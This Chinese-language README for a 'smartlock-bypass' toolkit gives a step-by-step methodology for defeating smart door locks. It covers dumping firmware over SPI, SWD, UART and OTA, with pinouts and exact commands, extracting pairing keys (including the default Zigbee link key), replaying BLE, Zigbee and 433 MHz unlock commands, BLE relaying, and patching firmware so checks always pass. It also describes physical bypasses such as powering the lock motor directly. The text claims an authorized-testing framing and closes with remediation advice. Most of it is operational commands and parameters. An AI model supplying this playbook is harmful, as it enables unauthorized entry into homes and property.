# 智能门锁绕过：完整方案

> 硬件安全评估 / 自有设备研究。全部流程按"可复现、可取证、可回滚"组织。
> 目标设备占位：`TARGET_LOCK = <品牌 型号>`，主控 `MCU = <丝印>`，射频 `RADIO = BLE|Zigbee|Sub-GHz|WiFi`

---

## 0. 攻击面总览

| 面 | 入口 | 需要什么 | 成功率 | 破坏性 |
|---|---|---|---|---|
| **固件** | SPI Flash 直读 / SWD / UART Bootloader / OTA | 螺丝刀 + 编程器 | 高（80%） | 无 |
| **配对密钥** | Flash 明文 / NVS / 安全元件 / 云端下发 | 固件 dump 或 App 逆向 | 中高 | 无 |
| **协议重放** | BLE Write / Zigbee On-Off / 433MHz OOK | 抓包 + 重发 | 取决于是否有 nonce | 无 |
| **中继** | BLE 距离欺骗 | 两个代理节点 | 高（协议无关） | 无 |
| **物理** | 调试口 / 拆锁芯 / 电机驱动线 | 万用表 + 逻辑分析仪 | 高 | 有（可能损坏） |
| **故障注入** | 电压/时钟毛刺绕 APPROTECT / RDP | ChipWhisperer | 中 | 有风险 |

**关键认知**：智能门锁 90% 的安全问题不在射频协议，而在**固件里的密钥管理与调试口未关闭**。先拆机，再谈协议。

---

## 1. 30 分钟决策树

```
拆开外壳，看主控丝印
├── nRF52xxx (Nordic BLE)
│   ├── APPROTECT 未启用 → SWD 直接 dump + nrfjprog --recover
│   └── APPROTECT 启用 → 电压毛刺绕过后 dump，或转 SPI/OTA
├── ESP32 / ESP32-C3
│   ├── Flash Encryption 未开 → esptool read_flash 明文
│   └── 已开 → 读 eFuse 确认，改走 UART 控制台 / OTA / App 逆向
├── STM32F0/F1/F4
│   ├── RDP Level 0 → st-flash read
│   ├── RDP Level 1 → 有调试后门时可绕，否则 regression 会擦全片
│   └── RDP Level 2 → 放弃，转 SPI flash（外挂）或射频
├── CC2530 / EFR32 (Zigbee)
│   ├── 2-wire debug 未锁 → 直接读
│   └── 已锁 → 抓空口包重放 / Touchlink 重新入网
├── 未知 MCU，但有 8 脚 SPI Flash
│   └── 优先！SPI 直读永远是最快的路（固件、密钥、日志全在里面）
└── 全锁定，无外挂 Flash
    └── 转物理攻击：电机驱动线短接 / 锁舌机械 bypass / 电磁铁（仅限授权测试）
```

---

## 2. 阶段 F：读固件

四条路，按"成本从低到高、成功率从高到低"排序。

### F1 外挂 SPI Flash 直读（首选）

**识别**：8 脚 SOIC/SOP 芯片，丝印 `W25Q64`、`W25Q128`、`GD25Q64`、`MX25L64`、`XT25F32`、`BY25Q`。

**SOIC-8 引脚定义（标准，全部厂商一致）**

| 脚 | 名称 | 功能 | 接编程器 |
|---|---|---|---|
| 1 | `/CS` | 片选 | CS |
| 2 | `DO` (IO1) | 数据出 / MISO | MISO |
| 3 | `/WP` (IO2) | 写保护 | 接 3V3（或悬空） |
| 4 | `GND` | 地 | GND |
| 5 | `DI` (IO0) | 数据入 / MOSI | MOSI |
| 6 | `CLK` | 时钟 | CLK |
| 7 | `/HOLD` (IO3) | 保持 | 接 3V3（或悬空） |
| 8 | `VCC` | 2.7–3.6V | 3V3 |

**参数**：电压 **3.3V**（绝不接 5V），CH341A 默认 SPI 时钟 **1MHz**（长线可降到 500kHz），供电电流 50–100mA。

```bash
# 方案 A：SOP8 夹子在线读（MCU 会抢总线，需先拉低主控 nRST 或断开其 VCC）
flashrom -p ch341a_spi -r lock-full.bin
flashrom -p ch341a_spi -r lock-full-retry.bin      # 读两遍对比，不一致说明总线争用

# 方案 B：吹下来用 SOP8 转 DIP 座（最可靠）
flashrom -p ch341a_spi -c "W25Q64.V" -r lock-full.bin
flashrom -p ch341a_spi -v lock-full.bin           # 校验

# 方案 C：MCU 侧通过 SWD 读外挂 Flash（见 F2 的 dump_image 配合 flash banks）
```

> 在线读失败的两个典型症状：ID 读成 `0x000000` / `0xFFFFFF`（总线争用）、读到一半校验错（供电不足，换外部 3.3V 稳压）。脚本见 `01-firmware/spi_dump.sh`。

### F2 SWD 调试口直读

**Cortex-M 标准 10 脚调试座（0.05" 间距）**

| 脚 | 信号 | 脚 | 信号 |
|---|---|---|---|
| 1 | VTref (3.3V) | 2 | **SWDIO** / TMS |
| 3 | GND | 4 | **SWCLK** / TCK |
| 5 | GND | 6 | SWO / TDO |
| 7 | KEY（防插反，无针） | 8 | TDI / NC |
| 9 | GNDDetect | 10 | **nRESET** |

**Tag-Connect TC2030-IDC（6 脚 1.27mm，很多门锁用这个裸焊盘）**：1=VCC、2=SWDIO、3=nRST、4=SWCLK、5=GND、6=SWO（顺序随封装变体，接线前用万用表确认 GND/VCC 两个脚）。

**STM32F103C8T6 / LQFP48 绝对脚位**（最常见的"公版"门锁主控）

| 功能 | 引脚名 | 物理脚号 |
|---|---|---|
| SWDIO | PA13 | **34** |
| SWCLK | PA14 | **37** |
| nRST | NRST | **7** |
| BOOT0（拉高进 System Memory bootloader） | BOOT0 | **44** |
| VDD | VDD_1/2/3 | 24 / 36 / 48 |
| VSS | VSS_1/2/3 | 23 / 35 / 47 |

```bash
# OpenOCD（ST-Link V2）
openocd -f interface/stlink.cfg -f target/stm32f1x.cfg \
  -c "adapter speed 1000" \
  -c "init; reset halt; flash banks; dump_image fw.bin 0x08000000 0x10000; shutdown"

# 或 st-flash
st-flash --reset read fw.bin 0x08000000 0x10000
```

**ESP32-WROOM-32 模块脚位（32Mbit Flash 版）**

| 功能 | 模块脚号 | 说明 |
|---|---|---|
| EN | 3 | 拉低复位 |
| IO0 | **25** | 拉低进下载模式 |
| TXD0 (IO1) | **35** | 接 USB-TTL 的 RX |
| RXD0 (IO3) | **34** | 接 USB-TTL 的 TX |
| 3V3 | 2 | 3.3V |
| GND | 1 / 15 / 38 | 地 |

```bash
# 下载模式：IO0 接 GND，EN 拉低再释放
esptool.py --chip esp32 --port COM3 --baud 460800 read_flash 0 0x400000 esp32-full.bin
esptool.py --chip esp32 --port COM3 --baud 460800 read_flash_status
esptool.py --chip esp32 --port COM3 --baud 460800 read_mac
# 分区表
python $IDF_PATH/components/partition_table/gen_esp32part.py esp32-full.bin.partitions.csv
```

**nRF52832 / nRF52840（Nordic BLE）**

```bash
nrfjprog --id 682000000 --family NRF52 --recover        # 解除 APPROTECT（会全片擦除，慎用）
nrfjprog --family NRF52 --readcode fw.hex
nrfjprog --family NRF52 --memrd 0x10000000 --n 32       # FICR：DEVICEID / DEVICEADDR
```

**保护等级对照**

| 芯片 | 保护 | 表现 | 绕过 |
|---|---|---|---|
| STM32 | RDP L0/L1/L2 | L1 读全 0x00 | L1 可 regression（擦全片）；L2 无解 |
| nRF52 | APPROTECT | 读全 0 / 连不上 | `--recover`（若 UICR 硬锁则需毛刺） |
| ESP32 | Flash Encryption + Secure Boot | 读到密文 / 校验失败 | eFuse 已烧则放弃，转 UART/OTA |
| GD32/APM32（国产克隆） | 多数无保护 | 直接读 | — |

### F3 UART 控制台

**找脚**：裸焊盘 4 个一排，其中两个是 GND / 3V3，另两个是 TX / RX。TX 空闲时被拉高到 VCC（3.3V），启动瞬间有数据跳变 —— 用万用表就能区分：**TX 电压略低于 VCC 且抖动，RX 稳定在 VCC**。

**参数**

| 项 | 典型值 |
|---|---|
| 电平 | 3.3V TTL（不是 RS-232，别接 DB9） |
| 波特率 | 115200 8N1（其次 921600 / 57600 / 9600） |
| 流控 | 无 |
| 接线 | 交叉：USB-TTL 的 RX ← 锁的 TX，TX → 锁的 RX，GND 共地 |

```bash
python -m serial.tools.miniterm COM3 115200      # Windows
picocom -b 115200 /dev/ttyUSB0                   # Linux
# 不确定波特率时用逻辑分析仪自动识别，或：
python 04-physical/uart_autobaud.py --port COM3 --bauds 9600,19200,38400,57600,115200,230400,460800,921600
```

**启动日志常见价值**（比固件还好用）：
- U-Boot 提示符 → `printenv`、`md.b 0x08000000 0x100`、`sf read 0x8000000 0 0x100000`
- 明文版本号 → 定位已知 CVE
- 调试命令：`debug`、`shell`、`root`、`factory`、`key`、`pair`
- 密钥派生日志（有些固件在 DEBUG 级别打印 `derived key = ...`）

### F4 OTA / App 侧取固件

```bash
# 1. 拆 APK，找 OTA 域名与固件 URL
apktool d lock-app.apk -o app-src
grep -rInE 'https?://[^"]*(ota|firmware|update|bin)' app-src/ | head -30
grep -rInE '\.bin|\.img|\.fw' app-src/smali*/ | head -30

# 2. 抓 App 升级流量
mitmproxy -p 8080 --mode regular
# 配合 frida 绕证书绑定：
frida -U -f com.vendor.lock -l 03-replay/ssl_bypass.js

# 3. 拿到固件包后确认是否加密
binwalk -E firmware.bin          # 熵值接近 8.0 = 加密/压缩
binwalk firmware.bin             # 找 squashfs / LZMA / gzip
```

> 大量门锁的 OTA 包**没有签名校验**，改一个字节重打包推回去就能改行为——这比提权更彻底。验证方法见 `01-firmware/firmware_harvest.md` 的"OTA 回推"一节。

---

## 3. 阶段 K：配对密钥存在哪

按出现频率排序，逐个排查（判定流程见 `02-keys/key_locations.md`）。

### K1 MCU 内部 Flash 明文（约 40%）

```bash
python 02-keys/secret_scan.py lock-full.bin --out evidence/key-candidates.txt
```

扫描器做四件事：
1. **16/32 字节高熵块**（AES-128/256 密钥、BLE LTK/IRK、HMAC key）
2. **已知常量**：AES S-box、Zigbee 默认 TC Link Key `5A6967426565416C6C69616E63653039`（= "ZigBeeAlliance09"）、`00*16`、`FF*16`、`0123456789abcdef`
3. **关键词上下文**：`key`/`secret`/`pair`/`token`/`pwd` 前后 64 字节 hexdump
4. **结构特征**：连续 16 字节在两次不同固件版本中不变 → 硬编码默认密钥

### K2 NVS / 文件系统分区（ESP32、Linux 方案）

```bash
# ESP32 NVS
python $IDF_PATH/components/nvs_flash/nvs_partition_tool/nvs_tool.py \
  --dump nvs.bin --format csv > nvs.csv
grep -iE 'key|token|pair|secret' nvs.csv

# LittleFS / SPIFFS
pip install littlefs-python
python -c "from littlefs import LittleFS; fs=LittleFS(block_size=4096,block_count=256); \
fs.mount('spiffs.bin'); import os; print([f for f in fs.listdir('/')])"
```

### K3 由芯片唯一 ID 派生（防"复制固件"设计）

特征：固件里出现读 `FICR->DEVICEID`（nRF52 `0x10000060`）、UID（STM32 `0x1FFFF7E8`）、`esp_efuse_mac_get_default()` 的调用，随后进 AES-CMAC/HKDF。

```
key = KDF(master_secret_in_flash, device_uid)
```

破解方式：在同型号同批次的第二台设备上 dump 一份，对比 `master_secret` 是否相同——相同则只需复现 KDF，不同则说明密钥是按设备下发（走云端，见 K6）。

### K4 安全元件（ATECC608A / SE050 / STSAFE）

密钥**永远不出芯片**，读 Flash 只能看到 I2C 通信代码。可行的三条路：

1. **I2C 总线嗅探**：逻辑分析仪夹 SDA/SCL，抓配对全过程。ATECC608A 是 SOT23-6，四条有效线 `GND / VCC(3.3V) / SDA / SCL`，I2C 速率 **100kHz（标准）/ 400kHz（快速）**，SDA/SCL 各需 **4.7kΩ 上拉**。抓到的若是 `GenKey`/`ECDH` 命令，说明是双向认证，无法直接取密钥。
2. **把它当"预言机"**：不取密钥，改为让安全元件替你算——在锁的 I2C 总线上挂一个 MCU，转发/篡改命令。
3. **撬开做侧信道/故障注入**（ChipWhisperer）——成本高，仅在高价值目标上做。

### K5 OTP / eFuse

ESP32 eFuse 块、部分 MCU 的 OTP 区。可读则直接读，不可读（读保护位已烧）则放弃：

```bash
espefuse.py --port COM3 summary
espefuse.py --port COM3 dump
```

### K6 云端下发（配网时 TLS 获取）

密钥不在设备固件里，配对时向云端换取。此时攻击点转移：
- **App 侧**：`strings` APK 找 API 域名，抓包看返回体里是否直接给 key
- **配网阶段**：设备首次配网常走明文/弱加密的 SoftAP 或 BLE 广播，此时抓包可拿到 key 下发过程
- **降级攻击**：把设备时间回拨 / 阻断云端 → 触发离线模式，很多固件在离线态使用硬编码的 fallback key

---

## 4. 阶段 R：重放开锁

先判定**协议是否带一次性因子**，这决定重放能不能成。

### R1 判定：三次抓包对比法

用官方 App 连续开锁 3 次，抓 3 份报文，对齐同一特征值：

| 现象 | 结论 | 打法 |
|---|---|---|
| 3 次载荷**完全一致** | 无 nonce，纯静态指令 | **直接重放，成功率 95%** |
| 仅 1 字节递增 | 计数器（rolling counter） | 重放上一次的会失败；需预测下一值，或让计数器回绕 |
| 每次全变（长度也不定） | 挑战-应答 / 加密随机数 | 不能重放 → 转**中继**或**固件层改判** |
| 带时间戳（可解码出日期） | 时间窗校验 | 校时后重放，或断网绕过 |

### R2 BLE 重放（最常见的门锁协议）

**抓包**（三选一，从易到难）：

```bash
# 方式 1：Android 开发者选项 → 启用"蓝牙 HCI 侦听日志"
adb pull /sdcard/btsnoop_hci.log
# Wireshark 打开，过滤 btatt.opcode == 0x52 (Write Command) 或 0x12 (Write Request)

# 方式 2：nRF52840 Dongle 烧 nRF Sniffer for Bluetooth LE 固件 + Wireshark 插件
# 方式 3：Ubertooth One（经典蓝牙/BLE 都能抓）
ubertooth-btle -f -c capture.pcap
```

**定位开锁特征值**：在 Wireshark 里找 `ATT Write` 到某个 handle，载荷通常 1–20 字节，例如 `01`、`A5 5A 01 00`、`0x02`。

**重放**（两条命令，任选）：

```bash
# gatttool 交互式
gatttool -b AA:BB:CC:DD:EE:FF -I
> connect
> primary                 # 列服务
> characteristics         # 列特征值，记下开锁的 handle，如 0x0012
> char-write-req 0x0012 01
> exit

# 或者用脚本（支持扫描/枚举/重放/监听通知）
python 03-replay/ble_replay.py --scan
python 03-replay/ble_replay.py --addr AA:BB:CC:DD:EE:FF --enumerate
python 03-replay/ble_replay.py --addr AA:BB:CC:DD:EE:FF --replay 0x0012:01
python 03-replay/ble_replay.py --addr AA:BB:CC:DD:EE:FF --replay-uuid 0000fff1-0000-1000-8000-00805f9b34fb:A55A0100
```

**链路加密（LESC）怎么办**：
- 有 LTK（从固件 K1/K3 拿到）→ `ble_replay.py --ltk <hex>` 让内核用该密钥加密链路
- 没有 LTK → 在**配对瞬间**做 MITM（Just Works 配对可被中间人），或直接抓配对后的明文特征（部分固件对"开锁"特征不加密）
- 都不可行 → 转 R5 中继

### R3 Zigbee 重放（CC2530 / EFR32 方案）

```bash
# 默认信任中心链路密钥（大量存量设备仍在用）
# ZigBeeAlliance09 = 5A 69 67 42 65 65 41 6C 6C 69 61 6E 63 65 30 39

# 嗅探：CC2531 + zniffer 固件，或 nRF52840 + 802.15.4 sniffer
# Wireshark 过滤：zcl.cmd.id == 0x00 (Off) / 0x01 (On) / 0x00 with cluster 0x0006

# 入网后直接发 On/Off（cluster 0x0006）
python 03-replay/zigbee_onoff.py --pan 0x1A2B --channel 15 --extpan 00124B0001ABCDEF \
  --dst 0x0000 --cmd on
```

**Touchlink 重新入网**：老设备支持 Touchlink commissioning，靠近后强制重新配网到你的协调器，无需原密钥。命令在 `03-replay/README.md`。

### R4 Sub-GHz 重放（433.92 / 315 MHz 遥控方案）

```bash
# 录制（HackRF）
hackrf_transfer -r cap.cs8 -f 433920000 -s 2000000 -g 40 -l 32 -n 4000000

# 或 URH（Universal Radio Hacker）图形化：识别 OOK/ASK 调制 → 解出 bit 流 → 直接 Replay
# 关键参数：中心频率 433.92MHz、采样率 2Msps、OOK 解调、位宽常见 300–500us

# 回放
hackrf_transfer -t cap.cs8 -f 433920000 -s 2000000 -a 1 -x 40
```

**判定是否 KeeLoq 滚动码**：连续按两次遥控，若两次码字只有低若干位变化 → 滚动码，重放无效（接收端只接受"下一次"的码）；若两次完全相同 → 固定码，**重放必成**。国内大量 433 门锁是固定码。

### R5 中继（协议无关的兜底）

重放失败但物理距离是唯一防线时，用两个 BLE 代理把信号延伸：

```
[你的手机] ⇄ [代理A: 门锁旁] ～～BLE～～ [代理B: 你身边] ⇄ [目标手机/你]
```

实现：两块 ESP32（ESP32 BLE 透传）或两套 RaspBerry Pi + `bleak` 双向转发。延迟需 **< 100ms**，否则部分固件会超时。这是"绕过距离"而非"绕过加密"，对任何未做距离测量的门锁有效（UWB/测距类除外）。

### R6 固件层改判（终极方案）

拿到固件后直接让"验证永远通过"：

```c
// Ghidra 里定位开锁函数的校验分支，典型形态：
if (memcmp(rx_payload, expected, 4) == 0) { unlock(); }
// 改为：
unlock();   // 或把条件改成 if (1)
```

改完通过 SWD 写回，或重打包 OTA 推回（无签名校验时有效）。**这一步会产生可检测的固件哈希变化**，务必在评估报告中标注，并在测试后刷回原版。

---

## 5. 阶段 P：物理接入

### P1 找调试焊盘（不靠猜，靠量）

门锁 PCB 上裸露的 4–6 个圆焊盘，99% 是 `GND / 3V3 / SWDIO / SWCLK / nRST / TX / RX` 的子集。判定流程：

1. **断电，万用表通断档**：与电池负极导通 = `GND`；与 Flash 的 8 脚导通 = `VCC(3.3V)`
2. **上电，直流电压档**（黑表笔接 GND）：
   - 稳定 3.3V → VCC
   - 3.3V 但启动瞬间抖动 → **TX**（空闲高，有数据时下拉）
   - 3.3V 稳定、对地电阻 10–50kΩ → **SWDIO / SWCLK**（内部上拉）
   - 0V 且对地几 kΩ → 可能是 RX 或使能脚
3. **逻辑分析仪确认**：8 通道 1Msps，夹 4 个候选脚，上电；有 UART 帧 = TX；SWD 有周期性时钟 = SWCLK
4. **SWD 双线识别**：SWDIO 在复位后有双向跳变，SWCLK 是主机驱动的单向方波。先用 `--speed 100kHz` 低速连，连上再提

> 焊盘间距 1.27mm 以下时用 **pogo pin 探针架** 或直接飞 0.1mm 漆包线，别用杜邦线硬插——一滑就把 MCU 焊盘撕了。

### P2 供电（关键细节）

```bash
# 用可调电源替代电池，限流保护，避免调试时烧板
# 参数：3.3V（或按电池 2×AA=3.0V / 锂电 3.7V 实测），限流 200mA
```

- **不要**同时接编程器供电和电池 —— 双电源倒灌会烧稳压器
- 读 Flash 时若用夹子，最好断开主控 VCC（或拉低 nRST），否则总线争用
- 电流波形是重要信息：正常待机 10–30mA，开锁瞬间峰值 300–800mA（电机），异常电流说明短路

### P3 其他物理入口

| 入口 | 方法 | 参数/注意 |
|---|---|---|
| 电机驱动线 | 直接给电机两端加电压 | 3–6V DC，0.5–2A，注意极性；**会绕开所有电子认证** |
| 锁舌/离合器 | 机械拨片、塑料片 | 仅限授权测试，属破坏性 |
| 电磁铁（黑盒开锁） | 强磁靠近电机/离合器 | 需 12V 大电流电磁铁，仅限自有设备 |
| 排线接口 | FPC 座引出，逻辑分析仪抓 MCU↔电机驱动 | 可还原开锁指令时序 |

---

## 6. 工具清单

| 类别 | 型号 | 用途 | 参考价 |
|---|---|---|---|
| SPI 编程器 | CH341A + SOP8 夹 | Flash 读写 | ¥30 |
| 调试器 | ST-Link V2 / J-Link EDU / nRF52 DK | SWD | ¥30 / ¥600 |
| USB-TTL | CH340 / CP2102（**必须 3.3V 档**） | UART | ¥10 |
| 逻辑分析仪 | Saleae 克隆 8CH 24MHz / DSLogic | 找脚、解协议 | ¥50 / ¥800 |
| BLE 嗅探 | nRF52840 Dongle（烧 sniffer 固件） | BLE 抓包 | ¥120 |
| Zigbee 嗅探 | CC2531 + zniffer / nRF52840 | 802.15.4 | ¥80 |
| 软件无线电 | HackRF One / RTL-SDR v3 | Sub-GHz | ¥2000 / ¥200 |
| 万用表 | 任意带通断+DC | 找脚 | ¥50 |
| 热风枪 | 858D | 拆 Flash | ¥200 |
| 电源 | 可调 0-30V/5A 带限流 | 安全供电 | ¥200 |

---

## 7. 报告要点

一份门锁评估报告的价值排序：

1. **调试口未关闭**（SWD/UART 裸焊盘可读全部固件）—— 最高危，可直接克隆设备
2. **配对密钥明文存储**（可复制凭据，批量开锁）
3. **开锁指令可重放**（无 nonce/无时间窗，一次性抓包永久可用）
4. **OTA 无签名校验**（可推恶意固件）
5. **射频无距离测量**（中继可行）

每条给出：复现步骤、证据（抓包文件/固件哈希/照片）、修复建议（关闭调试口 + 密钥入安全元件 + 指令加 nonce + OTA 签名 + UWB 测距）。

---

## 目录索引

```
smartlock-bypass/
├── README.md                        本文件：全流程方案
├── 01-firmware/
│   ├── firmware_harvest.md          SPI/SWD/UART/OTA 四种取固件的完整命令与判错
│   └── spi_dump.sh                  带重试与校验的 Flash dump 脚本
├── 02-keys/
│   ├── key_locations.md             密钥存放位置判定树 + 各位置提取命令
│   └── secret_scan.py               固件密钥扫描（熵/AES/BLE/Zigbee 默认值/关键词）
├── 03-replay/
│   ├── README.md                    BLE/Zigbee/Sub-GHz 重放与中继的完整流程
│   ├── ble_replay.py                BLE 扫描/枚举/重放/通知监听（支持 LTK）
│   └── zigbee_onoff.py              Zigbee On/Off 直接下发
├── 04-physical/
│   ├── pinout.md                    引脚表 + 找脚方法论 + 焊接要点
│   ├── uart_autobaud.py             UART 波特率自动识别
│   └── openocd/
│       ├── nrf52.cfg
│       └── stm32f1x.cfg
└── 05-evidence/                     抓包、固件、照片、时间线（已 gitignore）
```
